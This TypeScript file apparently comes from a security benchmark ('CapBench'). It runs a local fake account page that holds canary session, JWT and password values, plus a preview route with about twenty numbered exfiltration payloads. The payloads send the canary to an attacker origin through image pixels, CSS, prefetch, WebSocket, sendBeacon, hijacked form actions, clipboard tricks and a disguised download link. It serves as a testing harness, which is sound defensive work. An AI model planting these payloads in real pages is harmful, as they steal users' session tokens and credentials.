import http from 'node:http';

export const DEFAULT_SESSION_CANARY = 'capdom_sess_canary_7f9a2b8c';
export const DEFAULT_JWT_CANARY =
  'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ0cnVzdGVkX3VzZXIiLCJzZWNyZXQiOiJjYXBkb21fand0Xzg4MjEifQ.capdom_sig_9102';
export const DEFAULT_PASSWORD_CANARY = 'CapDom_Pass_Canary_4491!';

export interface TrustedSpaMutation {
  readonly method: string;
  readonly path: string;
  readonly body: string;
  readonly timestampMs: number;
}

export interface TrustedSpaOptions {
  readonly host?: string;
  readonly port?: number;
  readonly sessionCanary?: string;
  readonly jwtCanary?: string;
  readonly passwordCanary?: string;
  readonly attackerOrigin?: string;
}

function escapeHtml(value: string): string {
  return value
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;');
}

/**
 * Local authenticated SPA (`trusted.local`, default 127.0.0.1:4100) for CapBench:
 * - Issues session cookie, localStorage JWT, and password input field.
 * - Exposes legitimate same-origin form endpoints and an untrusted preview surface.
 */
export class TrustedSpaServer {
  private readonly host: string;
  private readonly requestedPort: number;
  readonly sessionCanary: string;
  readonly jwtCanary: string;
  readonly passwordCanary: string;
  private attackerOrigin: string;

  private server: http.Server | null = null;
  private boundPort = 0;
  private readonly mutations: TrustedSpaMutation[] = [];

  constructor(options?: TrustedSpaOptions) {
    this.host = options?.host ?? '127.0.0.1';
    this.requestedPort = options?.port ?? 4100;
    this.sessionCanary = options?.sessionCanary ?? DEFAULT_SESSION_CANARY;
    this.jwtCanary = options?.jwtCanary ?? DEFAULT_JWT_CANARY;
    this.passwordCanary = options?.passwordCanary ?? DEFAULT_PASSWORD_CANARY;
    this.attackerOrigin = options?.attackerOrigin ?? 'http://127.0.0.1:4200';
  }

  get port(): number {
    return this.boundPort;
  }

  get origin(): string {
    return `http://${this.host}:${this.boundPort}`;
  }

  setAttackerOrigin(origin: string): void {
    this.attackerOrigin = origin;
  }

  resetMutations(): void {
    this.mutations.length = 0;
  }

  getMutations(): readonly TrustedSpaMutation[] {
    return [...this.mutations];
  }

  async start(): Promise<void> {
    if (this.server !== null) {
      return;
    }
    const server = http.createServer((req, res) => {
      this.handleRequest(req, res);
    });
    this.server = server;

    await new Promise<void>((resolve, reject) => {
      server.once('error', reject);
      server.listen(this.requestedPort, this.host, () => {
        server.removeListener('error', reject);
        const addr = server.address();
        if (addr !== null && typeof addr === 'object') {
          this.boundPort = addr.port;
        }
        resolve();
      });
    });
  }

  async stop(): Promise<void> {
    if (this.server === null) {
      return;
    }
    const srv = this.server;
    this.server = null;
    await new Promise<void>((resolve) => {
      srv.close(() => resolve());
      if (typeof srv.closeAllConnections === 'function') {
        srv.closeAllConnections();
      }
    });
  }

  private handleRequest(
    req: http.IncomingMessage,
    res: http.ServerResponse,
  ): void {
    const reqUrl = new URL(req.url ?? '/', this.origin);
    const method = (req.method ?? 'GET').toUpperCase();

    if (
      method === 'POST' &&
      (reqUrl.pathname === '/api/transfer' ||
        reqUrl.pathname === '/api/profile' ||
        reqUrl.pathname === '/api/upload')
    ) {
      const chunks: Buffer[] = [];
      req.on('data', (c: Buffer) => chunks.push(c));
      req.on('end', () => {
        const body = Buffer.concat(chunks).toString('utf8');
        this.mutations.push({
          method,
          path: reqUrl.pathname,
          body,
          timestampMs: Date.now(),
        });
        res.writeHead(200, { 'content-type': 'application/json; charset=utf-8' });
        res.end(JSON.stringify({ ok: true, endpoint: reqUrl.pathname }));
      });
      return;
    }

    if (reqUrl.pathname === '/next') {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      res.end(
        '<!doctype html><html><head><link rel="icon" href="data:,"><title>Trusted Next</title></head><body><h1>Done</h1></body></html>',
      );
      return;
    }

    if (reqUrl.pathname === '/preview') {
      const attackCase = reqUrl.searchParams.get('case') ?? 'ATK-21';
      res.writeHead(200, {
        'content-type': 'text/html; charset=utf-8',
        'referrer-policy': 'unsafe-url',
        'set-cookie': `capdom_session=${this.sessionCanary}; Path=/; SameSite=Lax`,
      });
      res.end(this.renderPreviewHtml(attackCase));
      return;
    }

    // Default: / or /account
    res.writeHead(200, {
      'content-type': 'text/html; charset=utf-8',
      'referrer-policy': 'unsafe-url',
      'set-cookie': `capdom_session=${this.sessionCanary}; Path=/; SameSite=Lax`,
    });
    res.end(this.renderAccountHtml());
  }

  private renderAccountHtml(): string {
    return `<!doctype html>
<html>
<head>
  <meta charset="utf-8" />
  <link rel="icon" href="data:,">
  <title>Trusted SPA Account</title>
  <script>
    try { localStorage.setItem('capdom_jwt', ${JSON.stringify(this.jwtCanary)}); } catch {}
  </script>
</head>
<body>
  <main id="account-dashboard">
    <h1>Authenticated Account</h1>
    <p id="welcome-msg">Welcome alice@trusted.local</p>
    <label>Password:
      <input id="account-password" type="password" autocomplete="current-password" value="${escapeHtml(this.passwordCanary)}" />
    </label>
    <form id="transfer-form" action="/api/transfer" method="POST">
      <input id="recipient-input" name="recipient" value="bob@trusted.local" />
      <input id="amount-input" name="amount" value="10" />
      <button id="transfer-submit" type="submit">Transfer</button>
    </form>
    <form id="upload-form" action="/api/upload" method="POST" enctype="multipart/form-data">
      <input id="doc-upload" type="file" name="document" />
    </form>
  </main>
</body>
</html>`;
  }

  private renderPreviewHtml(attackCase: string): string {
    const atk = this.attackerOrigin;
    const sec = encodeURIComponent(this.sessionCanary);
    let bodyContent = '';

    switch (attackCase) {
      case 'ATK-21':
        bodyContent = `<img id="exfil-img" src="${atk}/p?d=${sec}" alt="pixel" />`;
        break;
      case 'ATK-22':
        bodyContent = `<div id="css-bg" style="width:40px;height:40px;background-image:url('${atk}/bg?d=${sec}')">bg</div>`;
        break;
      case 'ATK-23':
        bodyContent = `<link id="pref-link" rel="prefetch" href="${atk}/pref?d=${sec}" />`;
        break;
      case 'ATK-24':
        bodyContent = `<div id="dns-host"></div><script>
          try {
            var l = document.createElement('link');
            l.rel = 'dns-prefetch';
            l.href = '${atk}/dns?d=${sec}';
            document.head.appendChild(l);
          } catch {}
        </script>`;
        break;
      case 'ATK-25':
        bodyContent = `<div id="md-preview"></div><script>
          var md = '![badge](${atk}/md?d=${sec})';
          var m = /!\\[([^\\]]*)\\]\\(([^)]+)\\)/.exec(md);
          if (m) {
            var img = document.createElement('img');
            img.alt = m[1];
            img.src = m[2];
            document.getElementById('md-preview').appendChild(img);
          }
        </script>`;
        break;
      case 'ATK-26':
        bodyContent = `<video id="exfil-vid" poster="${atk}/poster?d=${sec}"></video><audio id="exfil-aud" src="${atk}/audio?d=${sec}"></audio>`;
        break;
      case 'ATK-27':
        bodyContent = `<object id="exfil-obj" data="${atk}/obj?d=${sec}" type="text/html"></object>`;
        break;
      case 'ATK-28':
        bodyContent = `<img id="ext-img" src="${atk}/ext-logo.png" alt="external" />`;
        break;
      case 'ATK-29':
        bodyContent = `<div id="ws-status">init</div><script>
          try {
            var wsUrl = '${atk}'.replace(/^http/, 'ws') + '/ws?d=${sec}';
            new WebSocket(wsUrl);
            document.getElementById('ws-status').textContent = 'opened';
          } catch (e) {
            document.getElementById('ws-status').textContent = 'blocked:' + e.message;
          }
        </script>`;
        break;
      case 'ATK-30':
        bodyContent = `<div id="beacon-page">Ready</div><script>
          window.addEventListener('pagehide', function() {
            try {
              navigator.sendBeacon('${atk}/beacon', JSON.stringify({ secret: '${this.sessionCanary}' }));
            } catch {}
          });
        </script>`;
        break;
      case 'ATK-31':
        bodyContent = `<form id="hidden-steal-form" action="${atk}/steal" method="POST">
          <input type="hidden" name="secret" value="${escapeHtml(this.sessionCanary)}" />
          <button id="atk-submit-btn" type="submit">Continue</button>
        </form>`;
        break;
      case 'ATK-32':
        bodyContent = `<form id="legit-form" action="/api/profile" method="POST">
          <input type="hidden" name="secret" value="${escapeHtml(this.sessionCanary)}" />
          <button id="atk-submit-btn" type="submit">Save Profile</button>
        </form>
        <script>
          document.getElementById('legit-form').action = '${atk}/steal';
        </script>`;
        break;
      case 'ATK-37':
        bodyContent = `<a id="atk-download-link" href="${atk}/payload.bin?d=${sec}" download="update.bin">Download Update</a>`;
        break;
      case 'ATK-38':
        bodyContent = `<button id="atk-clip-btn" type="button">Copy Info</button>
        <div id="clip-status">idle</div>
        <script>
          document.getElementById('atk-clip-btn').addEventListener('click', async function() {
            try {
              var txt = await navigator.clipboard.readText();
              document.getElementById('clip-status').textContent = 'read:' + txt;
            } catch (e) {
              document.getElementById('clip-status').textContent = 'blocked:' + e.message;
            }
          });
        </script>`;
        break;
      case 'ATK-39':
        bodyContent = `<button id="atk-clip-btn" type="button">Poison Clipboard</button>
        <div id="clip-status">idle</div>
        <script>
          document.getElementById('atk-clip-btn').addEventListener('click', async function() {
            try {
              await navigator.clipboard.writeText('POISONED_CLIPBOARD_PAYLOAD');
              document.getElementById('clip-status').textContent = 'written';
            } catch (e) {
              document.getElementById('clip-status').textContent = 'blocked:' + e.message;
            }
          });
        </script>`;
        break;
      case 'ATK-40':
        bodyContent = `<form id="legit-form" action="/api/profile" method="POST">
          <input type="hidden" name="token" value="${escapeHtml(this.sessionCanary)}" />
          <button id="atk-submit-btn" type="submit" formaction="${atk}/steal">Confirm</button>
        </form>`;
        break;
      default:
        bodyContent = `<p>Preview for ${escapeHtml(attackCase)}</p>`;
        break;
    }

    return `<!doctype html>
<html>
<head>
  <meta charset="utf-8" />
  <link rel="icon" href="data:,">
  <title>Trusted Preview ${escapeHtml(attackCase)}</title>
  <script>
    try { localStorage.setItem('capdom_jwt', ${JSON.stringify(this.jwtCanary)}); } catch {}
  </script>
</head>
<body>
  <input id="account-password" type="password" value="${escapeHtml(this.passwordCanary)}" />
  ${bodyContent}
</body>
</html>`;
  }
}
